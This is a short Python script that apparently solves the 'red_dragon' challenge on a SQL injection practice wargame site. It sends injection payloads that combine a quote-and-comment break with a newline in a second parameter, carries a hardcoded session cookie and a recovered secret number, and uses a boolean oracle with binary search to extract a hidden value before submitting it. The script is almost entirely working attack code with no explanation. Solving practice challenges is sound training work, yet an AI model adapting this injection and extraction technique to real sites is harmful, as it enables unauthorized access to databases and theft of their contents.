import requests

url = "https://los.rubiya.kr/chall/red_dragon_b787de2bfe6bc3454e2391c4e7bb5de8.php"

def req(id, no):
    res = requests.get(url, params={
        'id': id,
        'no': no
    }, cookies={'PHPSESSID': 'o09bi8u18h43iist1uh8pjndq0'})
    return res.text

def leak(payload, no):
    resp = req(f"'||{payload}#", f"\n{no}")

    return "hello admin" in resp.lower()

upper = '1'

while True:
    print("Trying:", upper)

    if not leak('no>', f'{upper}0'):
        print("Max:", upper)
        upper += '0'
        break

    upper += '0'

low = 1 
high = int(upper)

def binary_search(low, high):
    mid = low + (high - low) // 2

    print(f"Range: {low}-{high}")

    if leak('no=', mid):
        print("Found:", mid)
        return mid
    elif leak('no>', mid):
        return binary_search(mid + 1, high)
    else:
        return binary_search(low, mid - 1)

secret = binary_search(low, high)

secret = 586482014

if 'clear' in req('admin', secret).lower():
    print("> Success")